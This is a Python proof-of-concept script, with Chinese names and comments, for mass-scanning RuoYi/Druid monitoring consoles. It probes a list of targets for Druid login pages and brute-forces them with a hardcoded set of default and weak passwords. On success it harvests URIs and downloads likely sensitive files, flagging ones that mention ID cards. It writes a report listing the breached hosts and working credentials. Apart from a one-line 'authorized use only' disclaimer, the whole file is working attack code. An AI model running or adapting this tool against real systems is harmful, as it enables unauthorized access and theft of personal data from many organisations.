#!/usr/bin/env python3
# -*- coding: utf-8 -*-

"""
RuoYi Druid 弱口令爆破 + 未授权访问批量检测POC（进度可视化 + 报告优化版）
仅供授权安全测试使用
"""

import json
import argparse
import threading
import time
import os
from urllib.parse import urljoin
from concurrent.futures import ThreadPoolExecutor, as_completed

import requests
import urllib3
urllib3.disable_warnings() # 忽略证书警告

# 兼容 Windows CMD 的颜色显示
if os.name == 'nt':
    os.system('')

# ================== 配置区域 ==================
# 弱口令组合（按优先级排序）
弱口令组合 = [
    ("ruoyi", "123456"),
    ("admin", "123456"),
    ("admin", "admin"),
    ("admin", "admin123"),
    ("admin", "admin888"),
    ("ry", "123456"),
    ("druid", "druid"),
    ("druid", "123456"),
    ("root", "root123"),
    ("root", "123456"),
    ("guest", "guest"),
    ("test", "test"),
]

# Druid登录页可能存在的路径
登录页路径列表 = [
    "/druid/login.html",
    "/prod-api/druid/login.html",
    "/api/druid/login.html",
    "/druid/index.html",
    "/dev-api/druid/login.html",
    "/admin/druid/login.html",
    "/admin-api/druid/login.html",
]

敏感后缀 = ['.pdf', '.rar', '.zip', '.doc', '.docx', '.xls', '.xlsx', '.png', '.jpg', '.jpeg']
超时秒数 = 10
用户代理 = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/145.0.0.0 Safari/537.36"

# 颜色定义
绿色 = '\033[92m'
红色 = '\033[91m'
黄色 = '\033[93m'
青色 = '\033[96m'
紫色 = '\033[95m'
重置 = '\033[0m'
# ============================================

# 全局进度控制与打印锁（防止多线程日志错位）
进度锁 = threading.Lock()
打印锁 = threading.Lock() 
当前完成数 = 0
总目标数 = 0


def 探测登录页(基础网址):
    """找到第一个可访问的Druid登录页"""
    for 路径 in 登录页路径列表:
        完整网址 = urljoin(基础网址, 路径)
        try:
            resp = requests.get(完整网址, timeout=超时秒数, allow_redirects=False, headers={"User-Agent": 用户代理}, verify=False)
            if resp.status_code == 200 and "druid" in resp.text.lower():
                return 完整网址, 路径
        except:
            continue
    return None, None


def 构造提交接口(登录页路径):
    """根据登录页路径构造submitLogin接口路径"""
    if 登录页路径.endswith("login.html"):
        return 登录页路径.replace("login.html", "submitLogin")
    if 登录页路径.endswith("index.html"):
        return 登录页路径.replace("index.html", "submitLogin")
    base_dir = 登录页路径.rsplit("/", 1)[0]
    return f"{base_dir}/submitLogin"


def 尝试登录(基础网址, 登录页路径, 用户名, 密码):
    """使用标准请求包格式尝试登录"""
    登录页完整网址 = urljoin(基础网址, 登录页路径)
    提交接口路径 = 构造提交接口(登录页路径)
    提交完整网址 = urljoin(基础网址, 提交接口路径)

    sess = requests.Session()
    sess.headers.update({
        "User-Agent": 用户代理,
        "X-Requested-With": "XMLHttpRequest",
        "Content-Type": "application/x-www-form-urlencoded; charset=UTF-8",
        "Origin": 基础网址,
        "Referer": 登录页完整网址,
        "Accept": "text/plain, */*; q=0.01",
        "Accept-Language": "zh-CN,zh;q=0.9",
    })

    try:
        sess.get(登录页完整网址, timeout=超时秒数, verify=False)
    except:
        pass

    data = f"loginUsername={用户名}&loginPassword={密码}"
    try:
        resp = sess.post(提交完整网址, data=data, timeout=超时秒数, allow_redirects=False, verify=False)
        if resp.status_code == 302 and "index.html" in resp.headers.get("Location", ""):
            return sess, True
        if resp.status_code == 200:
            try:
                j = resp.json()
                if j.get("success") is True or j.get("code") == 200:
                    return sess, True
            except:
                if "success" in resp.text.lower():
                    return sess, True
        return sess, False
    except Exception:
        return sess, False


def 爆破弱口令(基础网址, 登录页路径):
    """按优先级爆破，带进度显示及锁控制"""
    for idx, (user, pwd) in enumerate(弱口令组合, 1):
        # 加锁防止多线程打印时文字交叠
        with 打印锁:
            print(f"    [尝试 {idx}/{len(弱口令组合)}] 测试 {user}/{pwd} ...", end="", flush=True)
        
        sess, ok = 尝试登录(基础网址, 登录页路径, user, pwd)
        
        with 打印锁:
            if ok:
                # 满足要求：用黄色标记，写弱口令爆破成功 登录成功
                print(f" {黄色}[成功] 弱口令爆破成功 登录成功{重置}")
                return sess, user, pwd
            else:
                print(f" {红色}[失败]{重置}")
    return None, None, None


def 获取所有URI(会话, 基础网址):
    """从 /druid/weburi.json 获取URI列表"""
    接口路径 = urljoin(基础网址, "/druid/weburi.json")
    try:
        resp = 会话.get(接口路径, timeout=超时秒数, verify=False)
        if resp.status_code == 200:
            data = resp.json()
            if isinstance(data, list):
                return [item.get("URI") for item in data if item.get("URI")]
            elif isinstance(data, dict) and "content" in data:
                return [item["URI"] for item in data["content"] if "URI" in item]
    except:
        pass
    return []


def 检测敏感文件(会话, 基础网址, uri):
    """检测单个URI是否未授权且为敏感文件"""
    完整网址 = urljoin(基础网址, uri)
    try:
        head = 会话.head(完整网址, timeout=5, allow_redirects=True, verify=False)
        if head.status_code != 200:
            return None
        resp = 会话.get(完整网址, timeout=超时秒数, stream=True, verify=False)
        if resp.status_code == 200:
            content_type = resp.headers.get("Content-Type", "").lower()
            for ext in 敏感后缀:
                if 完整网址.lower().endswith(ext) or ext in content_type:
                    return 完整网址
            if "application/octet-stream" in content_type:
                return 完整网址
            if "text" in content_type:
                chunk = next(resp.iter_content(chunk_size=512), b'')
                if b'\xe8\xba\xab\xe4\xbb\xbd\xe8\xaf\x81' in chunk or b'\xe8\x80\x83\xe8\xaf\x95' in chunk:
                    return 完整网址
    except:
        pass
    return None


def 扫描单个目标(目标, 成功列表, 失败列表, 锁):
    global 当前完成数
    
    # 目标标准化
    if not 目标.startswith("http"):
        目标 = "http://" + 目标
    基础 = 目标.rstrip('/')
    
    with 进度锁:
        当前数 = 当前完成数 + 1
    
    with 打印锁:
        print(f"\n[{当前数}/{总目标数}] {青色}[*] 正在扫描: {基础}{重置}")

    # 1. 探测登录页
    登录页URL, 登录页路径 = 探测登录页(基础)
    if not 登录页URL:
        with 打印锁:
            print(f"    {红色}[-] 未发现Druid登录页{重置}")
        with 锁:
            失败列表.append({"目标": 基础, "原因": "未发现Druid登录页"})
            当前完成数 += 1
        return

    with 打印锁:
        print(f"    {绿色}[+] 发现登录页: {登录页URL}{重置}")

    # 2. 爆破弱口令
    会话, 用户名, 密码 = 爆破弱口令(基础, 登录页路径)
    if not 会话:
        with 打印锁:
            print(f"    {红色}[-] 弱口令爆破失败{重置}")
        with 锁:
            失败列表.append({"目标": 基础, "原因": "弱口令爆破失败"})
            当前完成数 += 1
        return

    # 3. 获取URI列表
    uris = 获取所有URI(会话, 基础)
    
    # 如果获取不到 URI 列表，直接判定为数据泄露漏洞
    if not uris:
        with 打印锁:
            print(f"    {黄色}✅ 漏洞确认：存在数据泄露漏洞 (无法获取URI列表){重置}")
        with 锁:
            成功列表.append({
                "目标": 基础,
                "登录页": 登录页URL,
                "凭证": f"{用户名}/{密码}",
                "漏洞类型": "Druid 数据泄露漏洞 (弱口令)",
                "文件列表": []
            })
            当前完成数 += 1
        return

    with 打印锁:
        print(f"    [*] 获取到 {len(uris)} 个URI，检测未授权文件...")

    # 4. 并发检测敏感文件
    敏感文件 = []
    with ThreadPoolExecutor(max_workers=10) as ex:
        futures = {ex.submit(检测敏感文件, 会话, 基础, uri): uri for uri in uris}
        for f in as_completed(futures):
            url = f.result()
            if url:
                敏感文件.append(url)
                with 打印锁:
                    print(f"    {绿色}[!!!] 发现敏感文件: {url}{重置}")

    # 5. 记录结果
    if 敏感文件:
        with 打印锁:
            print(f"    {黄色}✅ 漏洞确认：弱口令 + 敏感文件泄露{重置}")
        with 锁:
            成功列表.append({
                "目标": 基础,
                "登录页": 登录页URL,
                "凭证": f"{用户名}/{密码}",
                "漏洞类型": "Druid 弱口令 + 敏感文件泄露",
                "文件列表": 敏感文件
            })
    else:
        with 打印锁:
            print(f"    {黄色}✅ 漏洞确认：弱口令登录成功 (未发现直接下载的敏感文件){重置}")
        with 锁:
            成功列表.append({
                "目标": 基础,
                "登录页": 登录页URL,
                "凭证": f"{用户名}/{密码}",
                "漏洞类型": "Druid 弱口令漏洞",
                "文件列表": []
            })
    
    with 锁:
        当前完成数 += 1


def main():
    global 总目标数
    
    parser = argparse.ArgumentParser(description="RuoYi Druid 弱口令爆破+未授权（优化版）")
    parser.add_argument("-f", "--file", required=True, help="目标列表文件")
    parser.add_argument("-o", "--output", default="漏洞结果.txt", help="输出文件")
    parser.add_argument("-t", "--threads", type=int, default=3, help="并发目标数")
    args = parser.parse_args()

    try:
        with open(args.file) as f:
            targets = [line.strip() for line in f if line.strip()]
    except FileNotFoundError:
        print(f"{红色}[!] 找不到目标文件: {args.file}{重置}")
        return
        
    总目标数 = len(targets)
    
    print(f"{绿色}===================================================={重置}")
    print(f"{绿色}[*] 扫描启动！共 {总目标数} 个目标，弱口令组合 {len(弱口令组合)} 组{重置}")
    print(f"{绿色}===================================================={重置}")

    成功列表 = []
    失败列表 = []
    锁 = threading.Lock()
    开始时间 = time.time()

    with ThreadPoolExecutor(max_workers=args.threads) as ex:
        futures = {ex.submit(扫描单个目标, t, 成功列表, 失败列表, 锁): t for t in targets}
        for f in as_completed(futures):
            try:
                f.result()
            except Exception as e:
                目标 = futures[f]
                with 打印锁:
                    print(f"{红色}[!] 扫描 {目标} 发生异常: {e}{重置}")
                with 锁:
                    失败列表.append({"目标": 目标, "原因": f"运行异常: {e}"})

    耗时 = time.time() - 开始时间
    成功数 = len(成功列表)
    失败数 = len(失败列表)

    # 输出汇总统计
    print("\n" + "=" * 60)
    print(f"{紫色}📊 扫描任务完成！总耗时: {耗时:.2f} 秒{重置}")
    print(f"{紫色}🔹 扫描目标总数: {总目标数}{重置}")
    print(f"{绿色}🟢 发现漏洞目标: {成功数}{重置}")
    print(f"{红色}🔴 未发现漏洞/失败: {失败数}{重置}")
    print("=" * 60)

    # ================= 导出报告 =================
    with open(args.output, "w", encoding="utf-8") as out:
        out.write("="*50 + "\n")
        out.write("RuoYi Druid 扫描报告\n")
        out.write("="*50 + "\n\n")

        out.write(f"📊 统计摘要:\n")
        out.write(f"  - 扫描总数: {总目标数}\n")
        out.write(f"  - 漏洞数量: {成功数}\n")
        out.write(f"  - 失败数量: {失败数}\n")
        out.write(f"  - 总耗时: {耗时:.2f} 秒\n\n")

        out.write("="*50 + "\n")
        out.write("✅ 成功目标详情 (弱口令/数据泄露/敏感文件)\n")
        out.write("="*50 + "\n\n")
        
        if 成功列表:
            for i, r in enumerate(成功列表, 1):
                out.write(f"[{i}] 目标: {r['目标']}\n")
                out.write(f"    漏洞类型: {r['漏洞类型']}\n")
                out.write(f"    登录页: {r['登录页']}\n")
                out.write(f"    凭证: {r['凭证']}\n")
                if r['文件列表']:
                    out.write(f"    敏感文件数量: {len(r['文件列表'])}\n")
                    out.write("    敏感文件列表:\n")
                    for u in r['文件列表']:
                        out.write(f"      - {u}\n")
                out.write("-" * 40 + "\n")
        else:
            out.write("无\n\n")

        out.write("="*50 + "\n")
        out.write("❌ 失败/未发现漏洞目标\n")
        out.write("="*50 + "\n\n")
        
        if 失败列表:
            for i, r in enumerate(失败列表, 1):
                out.write(f"[{i}] {r['目标']} - 原因: {r['原因']}\n")
        else:
            out.write("无\n")
        
        # ======= 在末尾单独列出所有漏洞网址 =======
        out.write("\n" + "="*50 + "\n")
        out.write("🎯 漏洞网址清单 (仅网址，方便复制)\n")
        out.write("="*50 + "\n\n")
        if 成功列表:
            for r in 成功列表:
                out.write(f"{r['目标']}\n")
        else:
            out.write("无\n")

    print(f"\n{绿色}详细报告已保存到: {args.output}{重置}")
    print(f"{黄色}注意：本脚本仅供已获得授权的合法测试使用！{重置}\n")


if __name__ == "__main__":
    main()